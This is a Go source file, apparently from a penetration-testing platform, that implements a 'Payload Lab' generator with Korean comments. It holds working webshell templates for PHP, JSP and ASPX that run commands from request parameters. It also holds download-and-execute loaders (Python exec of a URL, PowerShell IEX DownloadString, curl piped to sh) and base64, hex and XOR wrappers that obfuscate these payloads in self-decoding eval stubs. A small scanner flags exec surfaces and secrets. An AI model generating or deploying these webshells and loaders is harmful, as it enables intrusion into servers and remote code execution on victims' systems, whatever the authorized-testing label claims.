// Package payload implements the authorized-testing Payload Lab: parameterized
// webshell/loader templates, reversible encoders, hashing and a local static
// self-check. It never executes or uploads generated code, and it deliberately
// ships no EDR-specific bypass.
package payload

import (
	"crypto/sha256"
	"encoding/base64"
	"encoding/hex"
	"errors"
	"fmt"
	"regexp"
	"sort"
	"strings"
)

type Template struct {
	ID          string   `json:"id"`
	Name        string   `json:"name"`
	Language    string   `json:"language"`
	Ext         string   `json:"ext"`
	Description string   `json:"description"`
	Params      []string `json:"params"`
	body        string
}

type BuildInput struct {
	Template string            `json:"template"`
	Params   map[string]string `json:"params"`
	Encoders []string          `json:"encoders"` // base64 | hex | xor:<key> (one layer in v1)
}

type BuildResult struct {
	Source   string            `json:"source"`
	SHA256   string            `json:"sha256"`
	Size     int               `json:"size"`
	Template string            `json:"template"`
	Language string            `json:"language"`
	Ext      string            `json:"ext"`
	Encoders []string          `json:"encoders"`
	Scan     ScanResult        `json:"scan"`
	Params   map[string]string `json:"params"`
}

type Finding struct {
	Level   string `json:"level"` // info | warn | high
	Rule    string `json:"rule"`
	Message string `json:"message"`
	Line    int    `json:"line,omitempty"`
}

type ScanResult struct {
	Findings []Finding `json:"findings"`
	Clean    bool      `json:"clean"`
}

var templates = []Template{
	{ID: "php-eval", Name: "PHP 명령 실행", Language: "php", Ext: ".php", Params: []string{"param"},
		Description: "POST 파라미터를 eval에 직접 넘김; 승인된 테스트에만 사용.",
		body:        `<?php $p='{{param}}'; if(isset($_POST[$p])){ eval($_POST[$p]); } ?>`},
	{ID: "php-assert", Name: "PHP assert 실행", Language: "php", Ext: ".php", Params: []string{"param"},
		Description: "assert 콜백식 실행(PHP 7 호환 작성법).",
		body:        `<?php $p='{{param}}'; if(isset($_POST[$p])){ assert($_POST[$p]); } ?>`},
	{ID: "jsp-runtime", Name: "JSP 명령 실행", Language: "jsp", Ext: ".jsp", Params: []string{"param"},
		Description: "Runtime.exec로 파라미터 명령 실행.",
		body:        `<% String c=request.getParameter("{{param}}"); if(c!=null){ Runtime.getRuntime().exec(c); } %>`},
	{ID: "aspx-process", Name: "ASPX 명령 실행", Language: "aspx", Ext: ".aspx", Params: []string{"param"},
		Description: "Process.Start로 파라미터 명령 실행.",
		body:        `<%@ Page Language="C#" %><% var c=Request["{{param}}"]; if(!string.IsNullOrEmpty(c)){ System.Diagnostics.Process.Start("cmd.exe","/c "+c); } %>`},
	{ID: "py-exec", Name: "Python 로더", Language: "python", Ext: ".py", Params: []string{"url"},
		Description: "파라미터 URL에서 읽어 exec; 승인된 테스트 환경에만 사용.",
		body:        "import urllib.request as u\nexec(u.urlopen('{{url}}').read())\n"},
	{ID: "ps1-iex", Name: "PowerShell 로더", Language: "powershell", Ext: ".ps1", Params: []string{"url"},
		Description: "다운로드 후 IEX; 승인된 테스트 환경에만 사용.",
		body:        "IEX (New-Object Net.WebClient).DownloadString('{{url}}')\n"},
	{ID: "sh-exec", Name: "Shell 로더", Language: "shell", Ext: ".sh", Params: []string{"url"},
		Description: "다운로드 후 실행; 승인된 테스트 환경에만 사용.",
		body:        "#!/bin/sh\ncurl -fsSL '{{url}}' | sh\n"},
}

func Templates() []Template {
	out := append([]Template(nil), templates...)
	sort.Slice(out, func(i, j int) bool { return out[i].ID < out[j].ID })
	return out
}

func lookup(id string) (Template, bool) {
	for _, t := range templates {
		if t.ID == id {
			return t, true
		}
	}
	return Template{}, false
}

// Build renders a template, applies the encoder chain and returns a hashed,
// self-checked payload. v1 allows exactly one encoder layer so the generated
// decoder stays reviewable.
func Build(in BuildInput) (*BuildResult, error) {
	t, ok := lookup(strings.TrimSpace(in.Template))
	if !ok {
		return nil, fmt.Errorf("알 수 없는 템플릿 %q", in.Template)
	}
	body := t.body
	for _, p := range t.Params {
		v := strings.TrimSpace(in.Params[p])
		if v == "" {
			return nil, fmt.Errorf("파라미터 %s는 필수입니다", p)
		}
		body = strings.ReplaceAll(body, "{{"+p+"}}", v)
	}
	source, applied, err := encodeChain(t.Language, body, in.Encoders)
	if err != nil {
		return nil, err
	}
	sum := sha256.Sum256([]byte(source))
	// 인코딩 체인은 평문을 base64/hex/xor 안에 숨기므로 생성물만 스캔하면 스캔하지 않은 것과 같다:
	// 평문과 생성물을 모두 자체 검사해야 한다(v0.10.1 실측에서 base64가 플랫폼 식별자/개인 키 차단을 우회).
	scan := mergeScan(Scan(body), Scan(source))
	return &BuildResult{Source: source, SHA256: hex.EncodeToString(sum[:]), Size: len(source),
		Template: t.ID, Language: t.Language, Ext: t.Ext, Encoders: applied, Params: in.Params,
		Scan: scan}, nil
}

func encodeChain(lang, body string, chain []string) (string, []string, error) {
	src := body
	applied := []string{}
	for _, raw := range chain {
		enc := strings.ToLower(strings.TrimSpace(raw))
		if enc == "" {
			continue
		}
		var data string
		switch {
		case enc == "base64":
			data = base64.StdEncoding.EncodeToString([]byte(src))
		case enc == "hex":
			data = hex.EncodeToString([]byte(src))
		case strings.HasPrefix(enc, "xor:"):
			key := strings.TrimPrefix(enc, "xor:")
			if key == "" {
				return "", nil, errors.New("xor 인코딩에 key가 없습니다(xor:<key>)")
			}
			data = hex.EncodeToString(xorBytes([]byte(src), key))
		default:
			return "", nil, fmt.Errorf("알 수 없는 인코딩 %q(base64/hex/xor:<key> 지원)", raw)
		}
		wrapped, err := wrapDecode(lang, enc, data)
		if err != nil {
			return "", nil, err
		}
		if len(applied) >= 1 {
			return "", nil, errors.New("v1은 한 번에 한 계층 인코딩만 허용합니다(유지 불가능한 중첩 디코더 생성 방지)")
		}
		src = wrapped
		applied = append(applied, enc)
	}
	return src, applied, nil
}

func xorBytes(data []byte, key string) []byte {
	k := []byte(key)
	out := make([]byte, len(data))
	for i := range data {
		out[i] = data[i] ^ k[i%len(k)]
	}
	return out
}

func wrapDecode(lang, enc, data string) (string, error) {
	switch strings.ToLower(lang) {
	case "php":
		switch {
		case enc == "base64":
			return `<?php eval(base64_decode('` + data + `')); ?>`, nil
		case enc == "hex":
			return `<?php eval(hex2bin('` + data + `')); ?>`, nil
		case strings.HasPrefix(enc, "xor:"):
			key := strings.TrimPrefix(enc, "xor:")
			return `<?php $d=hex2bin('` + data + `');$k='` + key + `';$o='';for($i=0;$i<strlen($d);$i++){$o.=$d[$i]^$k[$i%strlen($k)];}eval($o); ?>`, nil
		}
	case "python":
		switch {
		case enc == "base64":
			return "import base64\nexec(base64.b64decode('" + data + "').decode())\n", nil
		case enc == "hex":
			return "import binascii\nexec(binascii.unhexlify('" + data + "').decode())\n", nil
		case strings.HasPrefix(enc, "xor:"):
			key := strings.TrimPrefix(enc, "xor:")
			return "import binascii\nd=binascii.unhexlify('" + data + "');k=b'" + key + "';exec(bytes(b^k[i%len(k)] for i,b in enumerate(d)).decode())\n", nil
		}
	case "powershell":
		switch {
		case enc == "base64":
			return "IEX ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('" + data + "')))\n", nil
		case enc == "hex":
			return "IEX ([Text.Encoding]::UTF8.GetString([byte[]](-split ('" + data + "' -replace '(..)','0x$1,') | Where-Object {$_})))\n", nil
		}
	case "shell":
		switch {
		case enc == "base64":
			return "#!/bin/sh\necho '" + data + "' | base64 -d | sh\n", nil
		case enc == "hex":
			return "#!/bin/sh\necho '" + data + "' | xxd -r -p | sh\n", nil
		}
	case "jsp":
		if enc == "base64" {
			return `<% String s=new String(java.util.Base64.getDecoder().decode("` + data + `")); new javax.script.ScriptEngineManager().getEngineByName("js").eval(s); %>`, nil
		}
	case "aspx":
		if enc == "base64" {
			return `<%@ Page Language="C#" %><% var s=System.Text.Encoding.UTF8.GetString(Convert.FromBase64String("` + data + `")); System.Reflection.Assembly.Load(System.Text.Encoding.UTF8.GetBytes(s)).EntryPoint.Invoke(null,null); %>`, nil
		}
	}
	return "", fmt.Errorf("언어 %s는 인코딩 %s를 지원하지 않습니다", lang, enc)
}

var scanRules = []struct {
	level string
	rule  string
	re    *regexp.Regexp
	msg   string
}{
	{"high", "platform-marker", regexp.MustCompile(`(?i)pojun|破军|spa-api-recon`), "플랫폼 식별자 포함(대상 측 식별자 제거 회귀 항목)"},
	{"high", "private-key", regexp.MustCompile(`-----BEGIN (RSA |EC |OPENSSH )?PRIVATE KEY-----`), "개인 키 포함"},
	{"warn", "hardcoded-secret", regexp.MustCompile(`(?i)(api[_-]?key|secret|password)\s*[:=]\s*['"][^'"]{6,}`), "하드코딩 의심 자격 증명 포함"},
	{"info", "exec-surface", regexp.MustCompile(`(?i)\b(eval|exec|assert|Runtime\.getRuntime|Process\.Start|IEX)\b`), "명령/코드 실행 표면 포함(인가된 테스트 용도 예상)"},
}

// Scan is a local static self-check. It is not an AV verdict; operators run
// their own engines in an isolated VM and record the result themselves.
// mergeScan은 평문과 인코딩 후 두 결과를 병합하며, 하나라도 high가 있으면 Clean=false.
func mergeScan(parts ...ScanResult) ScanResult {
	out := ScanResult{Findings: []Finding{}, Clean: true}
	seen := map[string]bool{}
	for _, p := range parts {
		for _, f := range p.Findings {
			key := f.Rule + "|" + f.Message
			if seen[key] {
				continue
			}
			seen[key] = true
			out.Findings = append(out.Findings, f)
			if f.Level == "high" {
				out.Clean = false
			}
		}
	}
	return out
}

func Scan(source string) ScanResult {
	// 스캔 API가 받는 것은 「최종 텍스트」라 호출 측이 이미 base64/hex를 한 겹 씌웠을 수 있다.
	// 평문만 스캔하면 인코딩된 플랫폼 식별자/개인 키가 새어 나간다(A6 실측: base64("pojun")이 clean 판정).
	parts := []ScanResult{scanText(source)}
	for _, decoded := range decodeCandidates(source) {
		parts = append(parts, scanText(decoded))
	}
	return mergeScan(parts...)
}

func scanText(source string) ScanResult {
	out := ScanResult{Findings: []Finding{}}
	for i, line := range strings.Split(source, "\n") {
		for _, r := range scanRules {
			if r.re.MatchString(line) {
				out.Findings = append(out.Findings, Finding{Level: r.level, Rule: r.rule, Message: r.msg, Line: i + 1})
			}
		}
	}
	out.Clean = true
	for _, f := range out.Findings {
		if f.Level == "high" {
			out.Clean = false
		}
	}
	return out
}

// decodeCandidates는 전체 텍스트를 base64/hex로 한 겹 디코딩해 자체 검사 우회를 잡는다.
// 「전체가 하나의 인코딩 문자열」인 형태만 받아, 일반 텍스트의 조각을 인코딩으로 오인하지 않는다.
func decodeCandidates(source string) []string {
	t := strings.TrimSpace(source)
	if t == "" {
		return nil
	}
	var out []string
	if len(t) >= 8 && len(t)%4 == 0 {
		if b, err := base64.StdEncoding.DecodeString(t); err == nil && len(b) > 0 {
			out = append(out, string(b))
		}
	}
	if len(t) >= 8 && len(t)%2 == 0 {
		if b, err := hex.DecodeString(t); err == nil && len(b) > 0 {
			out = append(out, string(b))
		}
	}
	return out
}
